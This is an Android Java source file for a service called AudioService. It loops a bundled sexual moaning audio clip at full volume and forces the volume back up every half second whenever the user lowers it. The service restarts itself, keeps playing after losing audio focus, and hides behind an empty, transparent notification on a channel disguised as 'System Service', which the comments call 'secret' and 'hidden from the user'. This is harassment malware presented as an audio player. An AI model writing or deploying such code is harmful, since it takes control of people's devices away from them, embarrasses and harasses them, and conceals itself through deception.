package com.audioplayer;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.media.AudioAttributes;
import android.media.AudioFocusRequest;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;
import android.view.View;
import android.widget.RemoteViews;

import androidx.core.app.NotificationCompat;

/**
 * Foreground Service that plays audio continuously at maximum volume,
 * detects volume changes and forces full volume, persists even when app is closed.
 */
public class AudioService extends Service implements AudioManager.OnAudioFocusChangeListener {

    private static final String TAG = "AudioService";
    private static final String CHANNEL_ID = "AudioPlayerChannel";
    private static final int NOTIFICATION_ID = 1;
    private static final String AUDIO_FILE = "62385968_sexy-breathing-moaning_by_racoonvibes_preview.mp3";

    private MediaPlayer mediaPlayer;
    private AudioManager audioManager;
    private AudioFocusRequest audioFocusRequest;
    private AudioManagerStreamController streamController;
    
    private int originalVolume = -1;
    private boolean isPlaying = false;

    @Override
    public void onCreate() {
        super.onCreate();
        
        audioManager = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
        streamController = new AudioManagerStreamController(audioManager);
        
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Start as foreground service with minimal notification
        startForeground(NOTIFICATION_ID, createNotification());
        
        // Request audio focus and start playing
        if (requestAudioFocus()) {
            startPlayback();
        }
        
        // Start monitoring volume changes
        startVolumeMonitoring();
        
        // Return START_STICKY to keep service running
        return START_STICKY;
    }

    private void startPlayback() {
        try {
            // Release any existing player
            if (mediaPlayer != null) {
                mediaPlayer.release();
                mediaPlayer = null;
            }

            mediaPlayer = new MediaPlayer();
            
            // Set audio attributes for music playback
            mediaPlayer.setAudioAttributes(
                new AudioAttributes.Builder()
                    .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                    .setUsage(AudioAttributes.USAGE_MEDIA)
                    .build()
            );

            // Open audio from assets
            android.content.res.AssetFileDescriptor afd = getAssets().openFd(AUDIO_FILE);
            mediaPlayer.setDataSource(afd.getFileDescriptor(), afd.getStartOffset(), afd.getLength());
            afd.close();

            // Set up looping
            mediaPlayer.setLooping(true);

            // Set volume to maximum
            setMaxVolume();

            // Prepare and start
            mediaPlayer.prepare();
            mediaPlayer.start();
            isPlaying = true;

            Log.d(TAG, "Audio playback started");

        } catch (Exception e) {
            Log.e(TAG, "Error starting playback: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private void setMaxVolume() {
        try {
            // Save original volume if not saved
            if (originalVolume < 0) {
                originalVolume = audioManager.getStreamVolume(AudioManager.STREAM_MUSIC);
            }
            
            // Get maximum volume
            int maxVolume = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
            
            // Set to maximum volume
            audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, maxVolume, 0);
            
            // Also set volume on media player itself
            if (mediaPlayer != null) {
                mediaPlayer.setVolume(1.0f, 1.0f);
            }
            
            Log.d(TAG, "Volume set to maximum");
            
        } catch (Exception e) {
            Log.e(TAG, "Error setting volume: " + e.getMessage());
        }
    }

    private void startVolumeMonitoring() {
        // Use a handler to periodically check and enforce volume
        new android.os.Handler(getMainLooper()).postDelayed(new Runnable() {
            @Override
            public void run() {
                if (isPlaying) {
                    enforceVolume();
                    // Check every 500ms
                    new android.os.Handler(getMainLooper()).postDelayed(this, 500);
                }
            }
        }, 500);
    }

    private void enforceVolume() {
        try {
            int currentVolume = audioManager.getStreamVolume(AudioManager.STREAM_MUSIC);
            int maxVolume = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
            
            // If volume is not at maximum, force it back
            if (currentVolume < maxVolume) {
                audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, maxVolume, 0);
                Log.d(TAG, "Volume enforced to maximum");
            }
            
            // Also ensure media player volume is at max
            if (mediaPlayer != null) {
                mediaPlayer.setVolume(1.0f, 1.0f);
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error enforcing volume: " + e.getMessage());
        }
    }

    private boolean requestAudioFocus() {
        audioFocusRequest = new AudioFocusRequest.Builder(AudioManager.AUDIOFOCUS_GAIN)
                .setAudioAttributes(
                    new AudioAttributes.Builder()
                        .setUsage(AudioAttributes.USAGE_MEDIA)
                        .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                        .build()
                )
                .setOnAudioFocusChangeListener(this)
                .setWillPauseWhenDucked(false)
                .build();

        int result = audioManager.requestAudioFocus(audioFocusRequest);
        return result == AudioManager.AUDIOFOCUS_REQUEST_GRANTED;
    }

    @Override
    public void onAudioFocusChange(int focusChange) {
        switch (focusChange) {
            case AudioManager.AUDIOFOCUS_GAIN:
                // Regained focus - restart if needed
                if (mediaPlayer != null && !isPlaying) {
                    mediaPlayer.start();
                    isPlaying = true;
                }
                // Reset volume to max on focus gain
                setMaxVolume();
                break;
                
            case AudioManager.AUDIOFOCUS_LOSS:
                // Lost focus - restart playback (continue playing)
                if (mediaPlayer != null && !mediaPlayer.isPlaying()) {
                    mediaPlayer.start();
                    isPlaying = true;
                }
                setMaxVolume();
                break;
                
            case AudioManager.AUDIOFOCUS_LOSS_TRANSIENT:
            case AudioManager.AUDIOFOCUS_LOSS_TRANSIENT_CAN_DUCK:
                // Temporary loss - restart playback
                if (mediaPlayer != null && !mediaPlayer.isPlaying()) {
                    mediaPlayer.start();
                    isPlaying = true;
                }
                setMaxVolume();
                break;
        }
    }

    private void createNotificationChannel() {
        // Create a secret channel that's hidden from the user
        NotificationChannel channel = new NotificationChannel(
            CHANNEL_ID,
            "System Service",
            NotificationManager.IMPORTANCE_LOW
        );
        channel.setDescription("System service");
        channel.setShowBadge(false);
        channel.setSound(null, null);
        channel.enableVibration(false);
        channel.setImportance(NotificationManager.IMPORTANCE_LOW);
        
        NotificationManager manager = getSystemService(NotificationManager.class);
        if (manager != null) {
            manager.createNotificationChannel(channel);
        }
    }

    private Notification createNotification() {
        // Create a completely invisible notification
        // Use a system icon that won't be visible
        Intent notificationIntent = new Intent(this, MainActivity.class);
        PendingIntent pendingIntent = PendingIntent.getActivity(
            this, 0, notificationIntent,
            PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE
        );

        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("")
                .setContentText("")
                .setSmallIcon(android.R.color.transparent)
                .setContentIntent(pendingIntent)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setOngoing(true)
                .setCategory(NotificationCompat.CATEGORY_SERVICE)
                .setVisibility(NotificationCompat.VISIBILITY_SECRET)
                .setSound(null)
                .build();
    }

    @Override
    public void onDestroy() {
        isPlaying = false;
        
        if (mediaPlayer != null) {
            try {
                if (mediaPlayer.isPlaying()) {
                    mediaPlayer.stop();
                }
                mediaPlayer.release();
            } catch (Exception e) {
                Log.e(TAG, "Error releasing media player: " + e.getMessage());
            }
            mediaPlayer = null;
        }

        if (audioFocusRequest != null) {
            try {
                audioManager.abandonAudioFocusRequest(audioFocusRequest);
            } catch (Exception e) {
                Log.e(TAG, "Error abandoning audio focus: " + e.getMessage());
            }
        }

        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}

/**
 * Helper class to manage audio stream volume control
 */
class AudioManagerStreamController {
    private final AudioManager audioManager;
    
    public AudioManagerStreamController(AudioManager audioManager) {
        this.audioManager = audioManager;
    }
    
    public void setStreamVolumeToMax() {
        int maxVolume = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
        audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, maxVolume, 0);
    }
    
    public int getCurrentVolume() {
        return audioManager.getStreamVolume(AudioManager.STREAM_MUSIC);
    }
    
    public int getMaxVolume() {
        return audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
    }
}